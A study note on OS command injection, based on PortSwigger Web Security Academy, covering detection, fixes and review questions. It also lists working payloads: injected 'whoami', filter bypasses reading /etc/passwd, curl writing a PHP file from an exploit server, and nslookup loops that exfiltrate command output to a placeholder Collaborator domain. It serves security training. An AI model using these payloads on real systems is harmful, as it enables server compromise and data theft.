# OS command injection

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *OS command injection*

Also called shell injection. Placeholders: `TARGET` is the vulnerable site and `COLLABORATOR` is your Burp Collaborator domain.

## Description

The application builds a shell command with user input. Shell metacharacters let the attacker add commands that run with the application's privileges. It normally means full compromise of the server, and a way into other internal systems.

**Variants**

| Variant | How you see the result |
| --- | --- |
| In-band | Command output in the response |
| Blind, time-based | Response delay |
| Blind, output redirection | You write a file and then download it |
| Blind, out-of-band | DNS or HTTP interaction, also valid when the command runs asynchronously |

## How to detect it

**Where to look:** features that call system tools, such as stock checks against legacy systems, sending email, image or PDF conversion, ping and diagnostics, backups. Test every parameter, because only one may reach the shell.

**Command separators**

| Separator | Systems | Behaviour |
| --- | --- | --- |
| `&` | Both | Runs both commands. On Unix, the first goes to the background |
| `&&` | Both | Second only if the first succeeds |
| `\|` | Both | Output of the first goes to the second |
| `\|\|` | Both | Second only if the first fails |
| `;` | Unix | Runs both commands |
| Newline (`%0a`) | Unix | Runs both commands |
| `` `cmd` `` and `$(cmd)` | Unix | Runs inside the original command |

1. Try `echo` with a unique string and look for it in the response.
2. If nothing appears, use a delay.
3. If there is no delay either, use a DNS lookup.
4. If the input is inside quotes, close them first: `"||id||"` or `'||id||'`.

Put a separator after your command too, so the rest of the original line does not break it.

## How to fix or prevent it

1. **Do not call system commands.** Use the language's own library or API.
2. If there is no alternative, **run the program without a shell**, passing arguments as a list, and validate the input against an allowlist, as a number, or as alphanumeric only.
3. **Do not try to escape metacharacters.** It is error-prone and often bypassed.
4. Run the process with the minimum privileges, and restrict its outbound traffic.

Vulnerable:

```python
os.system(f"branch-report.sh {item_id} {branch_id}")
```

Fixed:

```python
subprocess.run(["branch-report.sh", str(int(item_id)), str(int(branch_id))],
               capture_output=True, timeout=5)
```

On Windows, running a `.bat` or `.cmd` file always goes through `cmd.exe`, even with a list of arguments. Strict validation is still needed there.

## Techniques and payloads

### 1. Command output in the response

**When:** the response shows the raw result of the command.

```http
POST /catalog/check HTTP/1.1
Host: TARGET

itemId=1&branchId=1|whoami
```

Remember to encode `&` as `%26` inside a form body.

Lab: OS command injection, simple case (Apprentice)

### 2. Confirm with a delay

**When:** no output is returned.

**Identify:** the response takes as long as you asked. Change the number to confirm.

```text
email=x||ping+-c+10+127.0.0.1||
```

On Windows: `ping -n 10 127.0.0.1`.

Lab: Blind OS command injection with time delays (Practitioner)

### 3. Write the output to a readable file

**When:** you know a writable folder that the web server serves.

**Identify:** the path of images or static files, sometimes leaked by errors.

```text
email=||whoami>/var/www/images/output.txt||
```

Then:

```http
GET /download?name=output.txt HTTP/1.1
Host: TARGET
```

Delete the file afterwards on a real engagement.

Lab: Blind OS command injection with output redirection (Practitioner)

### 4. Out-of-band interaction and data exfiltration

**When:** the command runs in the background and nothing else works.

**Identify:** a DNS lookup in Collaborator.

```text
email=x||nslookup+COLLABORATOR||
```

Place the output in the subdomain:

```text
email=||nslookup+`whoami`.COLLABORATOR||
email=||nslookup+$(whoami).COLLABORATOR||
```

Labs:

- Blind OS command injection with out-of-band interaction (Practitioner)
- Blind OS command injection with out-of-band data exfiltration (Practitioner)

## Beyond the Academy

Additions that do not come from the Academy.

### Filter bypasses

```text
cat${IFS}/etc/passwd          space blocked
{cat,/etc/passwd}             space blocked (Bash)
cat</etc/passwd               space blocked
w'h'oami   w\hoami            keyword blocked
/???/c?t /etc/passwd          keyword blocked
echo d2hvYW1p|base64 -d|sh    several characters blocked
```

### Argument injection

If the program runs without a shell, separators do nothing, but a value starting with `-` may be read as an option. What works depends on how many arguments you control.

**One argument.** The whole value reaches the program as a single argument, spaces included, so the option and its value must be joined:

```text
curl:  -o/var/www/html/x.php              saves the response of the URL that the application requests
tar:   --use-compress-program=id          runs a command when creating or extracting
```

**Several arguments.** You control more than one value, or the application splits your input on spaces:

```text
curl:  -o /var/www/html/x.php http://EXPLOIT-SERVER/x
tar:   --checkpoint=1 --checkpoint-action=exec=id
```

Sent as a single argument, these two fail: `tar` answers that the `--checkpoint` value is not an integer, and `curl` treats everything after `-o` as the file name, so your URL is never requested.

Developers prevent it by placing `--` before user values, when the program supports it.

### Longer output over DNS

Each label holds up to 63 characters, and some characters are not valid. Encode, split and number each part, because the lookups can arrive out of order or more than once:

```bash
id | xxd -p | tr -d '\n' | fold -w 60 | { n=0; while read -r l || [ -n "$l" ]; do nslookup "$n.$l.COLLABORATOR"; n=$((n+1)); done; }
```

### Universal test string

Works outside quotes, inside single quotes and inside double quotes, on Unix:

```text
1;sleep 10;#';sleep 10;#";sleep 10;#
```

### Useful first commands

```text
Linux:    id; uname -a; ip a; ss -tlnp; env
Windows:  whoami /all & ver & ipconfig /all & netstat -an & tasklist
```

### Avoiding false positives

Test delays with at least two different values. For DNS, the interaction must contain data only the server knows, such as its hostname, so you can rule out a component that merely resolves domains it finds in text.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>A program is called with a list of arguments and without a shell. Is it safe?</summary>

Separators such as `;` have no effect, but argument injection remains: a value that starts with `-` may be read as an option. Some programs have options that write files or run other commands. The value needs an allowlist, and `--` before it if the program supports it.

</details>

<details>
<summary>Why does placing <code>--</code> before the value not always solve argument injection?</summary>

Not all programs support it, and it only affects positional arguments. It does not help if the value is part of an option, or if the program gives a special meaning to the argument itself, such as a URL with an unexpected scheme or a file name with `@`.

</details>

<details>
<summary>How can a blind injection be confirmed without false positives?</summary>

Use a delay that scales: if `sleep 5` and `sleep 10` give proportional times over several attempts, network noise is unlikely. A DNS interaction with a unique name confirms it independently, and often works where outbound HTTP is blocked.

</details>

<details>
<summary>What is the difference between command injection and code injection?</summary>

In command injection, the input reaches the operating system's shell. In code injection, the application's own language evaluates it, for example with `eval()`. The second can often lead to the first, but the causes and the fixes are different.

</details>

## References

- [Hunting asynchronous vulnerabilities](https://portswigger.net/research/hunting-asynchronous-vulnerabilities)
